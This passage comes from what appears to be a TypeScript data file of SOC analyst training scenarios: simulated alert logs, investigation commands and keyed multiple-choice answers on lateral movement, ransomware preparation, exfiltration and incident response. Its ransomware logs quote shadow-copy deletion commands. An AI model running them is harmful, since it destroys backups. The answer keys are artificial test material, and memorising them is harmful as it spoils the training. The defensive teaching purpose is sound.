    summary: { finding: 'Lateral movement via SMB admin shares from compromised endpoint to 5 servers', classification: 'true_positive', recommendation: 'Isolate all affected systems, disable compromised credentials, activate IR team' },
    steps: [
      {
        title: 'Review SIEM Correlation Rule',
        description: 'The SIEM fired a correlation rule: "Multiple admin share access from single endpoint in short timeframe."',
        tool: 'SIEM',
        skillTag: 'Correlation Analysis',
        logs: [
          { timestamp: '2026-03-06T06:45:00Z', source: 'siem', severity: 'critical', message: 'Correlation: WS-HR-015 accessed \\\\WIN-SRV01\\C$ \\\\WIN-SRV02\\C$ \\\\WIN-SRV03\\ADMIN$ within 180 seconds', raw: '[SIEM-CORR] Rule: Lateral_Movement_SMB | Triggered: 5 unique admin share accesses from 10.10.50.15 in 180s | Credential: admin.jdoe | Targets: WIN-SRV01, WIN-SRV02, WIN-SRV03, WIN-SRV04, WIN-SRV05' },
        ],
        terminalCommands: [
          { command: 'grep "admin.jdoe" /var/log/siem/correlated.log | tail -5', output: '06:45:01 WS-HR-015 → WIN-SRV01 C$ admin.jdoe SUCCESS\n06:45:18 WS-HR-015 → WIN-SRV02 C$ admin.jdoe SUCCESS\n06:45:42 WS-HR-015 → WIN-SRV03 ADMIN$ admin.jdoe SUCCESS\n06:46:11 WS-HR-015 → WIN-SRV04 C$ admin.jdoe SUCCESS\n06:46:55 WS-HR-015 → WIN-SRV05 C$ admin.jdoe SUCCESS' },
        ],
        decision: {
          question: 'An HR workstation accessing admin shares on 5 servers in 3 minutes using domain admin credentials. What is this?',
          options: [
            { label: 'Lateral movement — the endpoint is compromised and the attacker is using stolen admin credentials to spread', correct: true, feedback: 'Correct. HR workstations have no legitimate reason to access admin shares on servers. This is textbook lateral movement using compromised credentials.' },
            { label: 'IT admin performing remote maintenance from their desk', correct: false, feedback: 'The source is an HR workstation, not an IT admin machine. The credential admin.jdoe should not be used from HR endpoints.' },
          ],
        },
      },
    ],
  },
  {
    moduleId: 10,
    alertTimestamp: '2026-03-06T10:12:00Z',
    alertId: 'AN-SOC-2026-0010',
    summary: { finding: 'Pre-ransomware activity — shadow copy deletion and mass file enumeration on finance endpoint', classification: 'true_positive', recommendation: 'Immediately isolate endpoint, check all connected file shares, activate incident response' },
    steps: [
      {
        title: 'Review EDR Process Timeline',
        description: 'EDR flagged suspicious activity on WS-FIN-007. Review the process execution timeline.',
        tool: 'EDR Console',
        skillTag: 'Endpoint Forensics',
        logs: [
          { timestamp: '2026-03-06T10:12:00Z', source: 'edr', severity: 'critical', message: 'vssadmin.exe Delete Shadows /All /Quiet — shadow copies being deleted', raw: '[EDR] WS-FIN-007 | PID:5544 vssadmin.exe | CMD: Delete Shadows /All /Quiet | Parent: cmd.exe (PID:5540) | User: jsmith' },
          { timestamp: '2026-03-06T10:12:05Z', source: 'edr', severity: 'critical', message: 'wmic.exe shadowcopy delete — backup deletion via WMI', raw: '[EDR] WS-FIN-007 | PID:5548 wmic.exe | CMD: shadowcopy delete | Parent: cmd.exe (PID:5540)' },
          { timestamp: '2026-03-06T10:12:30Z', source: 'edr', severity: 'critical', message: 'Mass file enumeration: 15,000+ files accessed in Documents, Desktop, Network Shares', raw: '[EDR] WS-FIN-007 | File Events: 15,247 READ operations in 30 seconds | Targets: C:\\Users\\*, \\\\file-srv\\finance$\\*' },
        ],
        terminalCommands: [
          { command: 'Get-WmiObject Win32_ShadowCopy', output: '(no shadow copies found — all deleted)' },
          { command: 'Get-EventLog -LogName System | Where {$_.EventID -eq 36} | Select -First 3', output: 'Volume Shadow Copy Service: Deleted shadow copy {GUID} of volume C:\\' },
        ],
        decision: {
          question: 'Shadow copy deletion + mass file enumeration. What is about to happen?',
          options: [
            { label: 'Ransomware deployment is imminent — the attacker is deleting backups before encrypting files', correct: true, feedback: 'Correct. Deleting shadow copies removes the victim\'s ability to recover files, followed by mass file enumeration to identify encryption targets. This requires IMMEDIATE isolation.' },
            { label: 'User is cleaning up disk space', correct: false, feedback: 'Users do not use vssadmin or wmic to delete shadow copies. This is a textbook ransomware preparation pattern.' },
          ],
        },
      },
    ],
  },
  {
    moduleId: 11,
    alertTimestamp: '2026-03-06T15:22:00Z',
    alertId: 'AN-SOC-2026-0011',
    summary: { finding: 'Data exfiltration — 2.5 GB uploaded to uncategorized cloud storage via HTTPS', classification: 'true_positive', recommendation: 'Block destination, isolate endpoint, determine what data was exfiltrated, notify data protection officer' },
    steps: [
      {
        title: 'Analyze Network Flow Data',
        description: 'Network monitoring detected a sustained 2.5 GB upload from an endpoint to an uncategorized domain.',
        tool: 'Network Monitor',
        skillTag: 'Network Forensics',
        logs: [
          { timestamp: '2026-03-06T15:22:00Z', source: 'netflow', severity: 'warning', message: 'WS-MKT-009 (10.10.50.109) → 104.21.55.33:443 — 2.5 GB transferred in 15 minutes', raw: 'SrcIP: 10.10.50.109 | DstIP: 104.21.55.33 | DstPort: 443 | Protocol: TLS1.3 | BytesSent: 2,684,354,560 | Duration: 900s | Domain: secure-file-drop.cloud' },
        ],
        terminalCommands: [
          { command: 'tcpdump -nn "host 104.21.55.33" -c 5', output: '15:22:01.234 10.10.50.109.52341 > 104.21.55.33.443: Flags [P.], seq 1:1461, ack 1, len 1460\n15:22:01.235 10.10.50.109.52341 > 104.21.55.33.443: Flags [P.], seq 1461:2921, ack 1, len 1460' },
          { command: 'whois 104.21.55.33 | grep -i "org"', output: 'org: Cloudflare, Inc.' },
        ],
        decision: {
          question: '2.5 GB uploaded to an uncategorized cloud storage domain via HTTPS. What is the primary concern?',
          options: [
            { label: 'Potential data exfiltration — the volume, destination, and lack of categorization are all red flags', correct: true, feedback: 'Correct. Large uploads to uncategorized domains are a top indicator of data exfiltration. The HTTPS encryption makes content inspection impossible without SSL decryption.' },
            { label: 'Could be a cloud backup service — check with the user first', correct: false, feedback: 'SOC procedure requires immediate containment of suspected data exfiltration. User verification comes after blocking the transfer.' },
          ],
        },
      },
    ],
  },
  {
    moduleId: 12,
    alertTimestamp: '2026-03-06T22:15:00Z',
    alertId: 'AN-SOC-2026-0012',
    summary: { finding: 'Service account svc-backup used interactively outside maintenance window', classification: 'true_positive', recommendation: 'Disable service account, investigate database queries, audit PAM logs' },
    steps: [
      {
        title: 'Review Service Account Activity',
        description: 'svc-backup logged in interactively to the database server at 10:15 PM — outside the 2-4 AM maintenance window.',
        tool: 'AD Auth Logs',
        skillTag: 'Identity Monitoring',
        logs: [
          { timestamp: '2026-03-06T22:15:00Z', source: 'ad-auth', severity: 'critical', message: 'Interactive logon: svc-backup on DB-PROD-01 — Logon Type 10 (RDP)', raw: 'EventID: 4624 | Account: svc-backup | Logon Type: 10 | Source: 10.10.50.88 | Target: DB-PROD-01 (10.10.40.10)' },
          { timestamp: '2026-03-06T22:15:00Z', source: 'ad-auth', severity: 'warning', message: 'svc-backup is a service account — interactive logon policy violation', raw: '[PAM] Alert: Service account svc-backup used for interactive session. Policy: SERVICE_ACCOUNTS_NO_INTERACTIVE' },
        ],
        decision: {
          question: 'A service account used for RDP login outside maintenance hours. Why is this critical?',
          options: [
            { label: 'Service accounts should never be used interactively — this indicates credential theft or insider misuse', correct: true, feedback: 'Correct. Service accounts are designed for automated processes. Interactive use, especially outside maintenance windows, is a strong indicator of compromised credentials or insider threat.' },
            { label: 'The DBA might be working late', correct: false, feedback: 'DBAs have personal accounts for interactive access. Using a service account bypasses individual accountability and audit trails.' },
          ],
        },
      },
    ],
  },
  {
    moduleId: 13,
    alertTimestamp: '2026-03-06T07:00:00Z',
    alertId: 'AN-SOC-2026-0013',
    summary: { finding: 'Critical CVE on web server being actively exploited from external IPs', classification: 'true_positive', recommendation: 'Apply emergency WAF rule, patch server, scan for IOCs' },
    steps: [
      {
        title: 'Review CVE and IDS Alerts',
        description: 'Vulnerability scanner found CVE-2026-1234 (CVSS 9.8) on the web server. IDS shows exploitation attempts.',
        tool: 'Vulnerability Scanner',
        skillTag: 'Vulnerability Assessment',
        logs: [
          { timestamp: '2026-03-06T07:00:00Z', source: 'vuln-scanner', severity: 'critical', message: 'CVE-2026-1234 (CVSS 9.8) — Remote Code Execution in web framework v3.2.1', raw: '[VULN] Host: WEBAPP-01 (10.10.30.10) | CVE: CVE-2026-1234 | CVSS: 9.8 | Type: RCE | Affected: WebFramework 3.2.1 | Fix: Upgrade to 3.2.5' },
          { timestamp: '2026-03-06T07:15:00Z', source: 'ids', severity: 'critical', message: 'Exploit attempt detected: CVE-2026-1234 from 185.143.223.44', raw: '[IDS] SID:2026001 | CVE-2026-1234 Exploit | Src: 185.143.223.44 | Dst: 10.10.30.10:443 | Action: ALERT' },
        ],
        decision: {
          question: 'A CVSS 9.8 vulnerability is being actively exploited. What is the immediate priority?',
          options: [
            { label: 'Apply emergency WAF blocking rule for the exploit signature while patching is coordinated', correct: true, feedback: 'Correct. Emergency virtual patching via WAF provides immediate protection while the development team prepares the actual patch.' },
            { label: 'Schedule the patch for the next maintenance window', correct: false, feedback: 'Active exploitation of a CVSS 9.8 vulnerability cannot wait for a scheduled window. Emergency action is required.' },
          ],
        },
      },
    ],
  },
  {
    moduleId: 14,
    alertTimestamp: '2026-03-06T05:00:00Z',
    alertId: 'AN-SOC-2026-0014',
    summary: { finding: 'Multi-stage attack detected: reconnaissance → phishing → credential theft → lateral movement → data access', classification: 'true_positive', recommendation: 'Activate full IR team, classify as P1 incident, prepare executive briefing' },
    steps: [
      {
        title: 'Timeline the Attack Chain',
        description: 'Multiple alerts over 4 hours suggest a coordinated attack. Map them to the MITRE ATT&CK kill chain.',
        tool: 'SIEM',
        skillTag: 'Attack Chain Analysis',
        logs: [
          { timestamp: '2026-03-06T01:00:00Z', source: 'fw', severity: 'info', message: 'Port scan from 91.234.56.78 against DMZ — Reconnaissance', raw: '[FW] SRC:91.234.56.78 DST:10.10.30.0/24 PROTO:TCP PORTS:80,443,8080,8443 ACTION:DETECT' },
          { timestamp: '2026-03-06T02:30:00Z', source: 'email-gw', severity: 'warning', message: 'Spearphishing email to admin@astranova.com — Initial Access', raw: '[EMAIL] From: support@vendor-portal.xyz To: admin@astranova.com Subject: "Account Verification Required"' },
          { timestamp: '2026-03-06T03:15:00Z', source: 'ad-auth', severity: 'warning', message: 'admin account authenticated from unexpected IP — Credential Theft', raw: 'EventID: 4624 | Account: admin.jones | Logon Type: 3 | Source: 10.10.50.200 (not admin workstation)' },
          { timestamp: '2026-03-06T04:00:00Z', source: 'siem', severity: 'critical', message: 'Admin shares accessed on 3 servers — Lateral Movement', raw: '[SIEM-CORR] admin.jones accessing C$ on WIN-SRV01, WIN-SRV02, DB-PROD-01' },
          { timestamp: '2026-03-06T05:00:00Z', source: 'db-audit', severity: 'critical', message: 'Bulk SELECT on customer_records table — Data Access', raw: '[DB] Query: SELECT * FROM customer_records LIMIT 100000 | User: admin.jones | Rows: 98,547' },
        ],
        decision: {
          question: 'You have mapped 5 stages of an attack over 4 hours. What is the incident classification?',
          options: [
            { label: 'Priority 1 — Confirmed multi-stage breach with data access, requires immediate IR activation and executive notification', correct: true, feedback: 'Correct. A coordinated attack that has reached data access stage is a confirmed breach requiring the highest priority response.' },
            { label: 'Priority 3 — Multiple unrelated alerts', correct: false, feedback: 'These alerts are clearly related: same attacker IP, progressive kill chain stages, and escalating severity. This is a coordinated attack.' },
          ],
        },
      },
    ],
  },
  {
    moduleId: 15,
    alertTimestamp: '2026-03-06T05:30:00Z',
    alertId: 'AN-SOC-2026-0015',
    summary: { finding: 'Active breach confirmed — executing L1 containment and evidence preservation', classification: 'true_positive', recommendation: 'Follow IR playbook, isolate systems, preserve evidence, support IR team' },
    steps: [
      {
        title: 'Execute IR Playbook Step 1: Contain',
        description: 'The IR team is activated. As L1, your role is to execute containment actions as directed.',
        tool: 'IR Playbook',
        skillTag: 'Incident Response',
        logs: [
          { timestamp: '2026-03-06T05:30:00Z', source: 'ir-playbook', severity: 'critical', message: 'IR Playbook activated: Containment Phase — isolate compromised systems', raw: '[IR] Playbook: DATA_BREACH_RESPONSE | Phase: CONTAINMENT | Assigned L1 Actions: Network isolation of WS-FIN-007, WIN-SRV01, WIN-SRV02, DB-PROD-01' },
        ],
        decision: {
          question: 'You are asked to isolate 4 systems. What is the correct order of operations?',
          options: [
            { label: 'Isolate the actively exfiltrating endpoint first, then servers with lateral movement, then the database last (preserve evidence)', correct: true, feedback: 'Correct. Priority is stopping active data loss first, then preventing further spread, while ensuring database evidence is preserved before isolation.' },
            { label: 'Isolate all 4 simultaneously by shutting them down', correct: false, feedback: 'Shutting down systems destroys volatile memory evidence. Network isolation via EDR or switch port disable preserves forensic data.' },
          ],
        },
      },
    ],
  },
  {
    moduleId: 16,
    alertTimestamp: '2026-03-06T06:00:00Z',
    alertId: 'AN-SOC-2026-0016',
    summary: { finding: 'PII exposure confirmed — regulatory notification deadlines active', classification: 'true_positive', recommendation: 'Track CERT-In 6-hour and DPDP 72-hour deadlines, prepare notification documents' },
    steps: [
      {
        title: 'Assess Regulatory Impact',
        description: 'The breach involved 98,547 customer records with PII. Determine regulatory notification requirements.',
        tool: 'GRC Dashboard',
        skillTag: 'Compliance Awareness',
        logs: [
          { timestamp: '2026-03-06T06:00:00Z', source: 'grc', severity: 'critical', message: 'Data classification: PII (name, email, phone, address) — 98,547 records exposed', raw: '[GRC] Breach Impact: 98,547 records | Data Types: PII (Name, Email, Phone, Address) | Jurisdiction: India (DPDP Act), CERT-In' },
          { timestamp: '2026-03-06T06:00:00Z', source: 'grc', severity: 'critical', message: 'CERT-In 6-hour deadline: 12:00 UTC | DPDP 72-hour deadline: March 9 06:00 UTC', raw: '[GRC] Timer: CERT-In Report Due: 2026-03-06T12:00:00Z (5h 59m remaining) | DPDP Notification Due: 2026-03-09T06:00:00Z (71h 59m remaining)' },
        ],
        decision: {
          question: 'Which regulatory deadline must the SOC track FIRST?',
          options: [
            { label: 'CERT-In 6-hour incident report — it has the shortest deadline', correct: true, feedback: 'Correct. CERT-In requires incident reporting within 6 hours. The DPDP Act notification has a 72-hour window. Always address the shortest deadline first.' },
            { label: 'DPDP Act 72-hour notification — it affects more people', correct: false, feedback: 'While DPDP affects more stakeholders, CERT-In has a 6-hour mandatory deadline. Missing it carries significant penalties.' },
          ],
        },
      },
    ],
  },
  {
    moduleId: 17,
    alertTimestamp: '2026-03-06T07:00:00Z',
    alertId: 'AN-SOC-2026-0017',
    summary: { finding: 'Executive briefing prepared with timeline, impact, actions, and recommendations', classification: 'true_positive', recommendation: 'Deliver structured brief using 5W1H framework' },
    steps: [
      {
        title: 'Prepare Executive Summary',
        description: 'The CISO wants a 5-minute briefing. Structure your findings using the 5W1H framework.',
        tool: 'Communication Hub',
        skillTag: 'Reporting',
        logs: [
          { timestamp: '2026-03-06T07:00:00Z', source: 'incident-mgr', severity: 'info', message: 'CISO briefing requested — prepare incident summary', raw: '[COMMS] Request: Executive Incident Brief | Requestor: CISO | Format: 5W1H | Deadline: 07:30 UTC' },
        ],
        decision: {
          question: 'Which information does the CISO need FIRST in the briefing?',
          options: [
            { label: 'Business impact and current containment status — executives need to know the damage and whether it is controlled', correct: true, feedback: 'Correct. Executives prioritize business impact over technical details. Lead with impact, then containment status, then technical summary.' },
            { label: 'The full MITRE ATT&CK technique mapping', correct: false, feedback: 'MITRE ATT&CK details are for the technical team. The CISO needs business impact, scope, and current risk posture.' },
          ],
        },
      },
    ],
  },
  {
    moduleId: 18,
    alertTimestamp: '2026-03-06T18:00:00Z',
    alertId: 'AN-SOC-2026-0018',
    summary: { finding: 'Shift handover completed with 3 open investigations documented', classification: 'true_positive', recommendation: 'Complete handover template, brief incoming analyst, transfer ticket ownership' },
    steps: [
      {
        title: 'Document Open Investigations',
        description: 'Your shift is ending with 3 open investigations. Prepare a proper handover for the incoming analyst.',
        tool: 'Ticketing System',
        skillTag: 'Shift Operations',
        logs: [
          { timestamp: '2026-03-06T18:00:00Z', source: 'shift-board', severity: 'info', message: 'End of shift — 3 open investigations requiring handover', raw: '[SHIFT] Open Cases:\n  INC-2026-0441: Phishing investigation (Medium) — awaiting sandbox results\n  INC-2026-0443: Suspicious RDP session (High) — endpoint isolated, L2 review pending\n  INC-2026-0445: Anomalous data transfer (Critical) — active monitoring, DLP team engaged' },
        ],
        decision: {
          question: 'What is the MOST critical element of a shift handover?',
          options: [
            { label: 'Context and pending actions for each open investigation — the incoming analyst must know exactly where each case stands', correct: true, feedback: 'Correct. Without proper context, the incoming analyst must restart investigations from scratch, wasting time and potentially missing critical deadlines.' },
            { label: 'Just the ticket numbers — they can read the details themselves', correct: false, feedback: 'Ticket numbers without context force the incoming analyst to spend valuable time understanding each case. This delays response and increases risk.' },
          ],
        },
      },
    ],
  },
  {
    moduleId: 19,
    alertTimestamp: '2026-03-06T08:00:00Z',
    alertId: 'AN-SOC-2026-0019',
    summary: { finding: 'Full shift simulation completed — all alert types handled', classification: 'true_positive', recommendation: 'Review performance metrics, identify areas for improvement, prepare for SOC readiness assessment' },
    steps: [
      {
        title: 'Triage Alert Queue',
        description: 'Your simulated shift begins. The queue has 15 alerts of varying severity. Prioritize and begin triage.',
        tool: 'SIEM',
        skillTag: 'Queue Management',
        logs: [
          { timestamp: '2026-03-06T08:00:00Z', source: 'siem', severity: 'info', message: 'Shift start — 15 alerts in queue: 2 Critical, 4 High, 6 Medium, 3 Low', raw: '[SIEM-QUEUE] Alert Distribution:\n  CRITICAL (2): Ransomware indicator, Active C2 communication\n  HIGH (4): Brute force, SQL injection attempt, Lateral movement, Phishing\n  MEDIUM (6): Policy violation, Failed VPN, Anomalous DNS, Config change, User lockout, Scan detected\n  LOW (3): Software update, Login from new device, Expired certificate' },
        ],
        decision: {
          question: 'You have 2 critical, 4 high, 6 medium, and 3 low alerts. What is your triage approach?',
          options: [
            { label: 'Critical alerts first (ransomware, C2), then high-severity in order of potential impact, document all actions', correct: true, feedback: 'Correct. Always triage by severity and potential business impact. Critical alerts like active ransomware or C2 require immediate response before moving to high-severity items.' },
            { label: 'Start with the low alerts to clear the queue quickly', correct: false, feedback: 'Never prioritize low alerts over critical ones. Active ransomware or C2 communication can cause catastrophic damage if not addressed immediately.' },
          ],
        },
      },
    ],
  },
];

export function getInteractiveScenario(moduleId: number): InteractiveScenario | undefined {
  return interactiveScenarios.find(s => s.moduleId === moduleId);
}
